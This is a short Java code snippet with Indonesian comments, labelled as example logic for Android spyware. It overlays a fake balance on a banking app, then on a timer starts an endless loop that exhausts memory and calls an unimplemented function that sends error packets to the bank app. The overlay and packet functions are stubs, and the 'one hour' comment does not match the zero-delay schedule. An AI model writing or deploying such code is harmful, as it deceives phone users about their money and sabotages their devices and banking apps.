// Contoh logika dalam Java/Kotlin untuk Android Spyware
public void startFakeBalanceAndCrashTimer() {
    // 1. Tampilkan uang palsu (Overlay di atas aplikasi bank)
    overlayView.showFakeBalance("Rp 999.999.999");

    // 2. Timer 1 Jam
    new Timer().schedule(new TimerTask() {
        public void run() {
            // 3. Jalankan proses berat setelah 1 jam
            new Thread(() -> {
                while (true) {
                    // Loop tak terbatas untuk menghabiskan RAM
                    List<String> data = new ArrayList<>();
                    for (int i = 0; i < 1000000; i++) {
                        data.add("GarbageData_" + i);
                    }
                }
            }).start();
            
            // 4. Kirim paket error ke aplikasi bank
            sendErrorPacketToBankApp(); 
        }
    }, 0, 60 * 60 * 1000); // 1 jam (3600 detik)
}
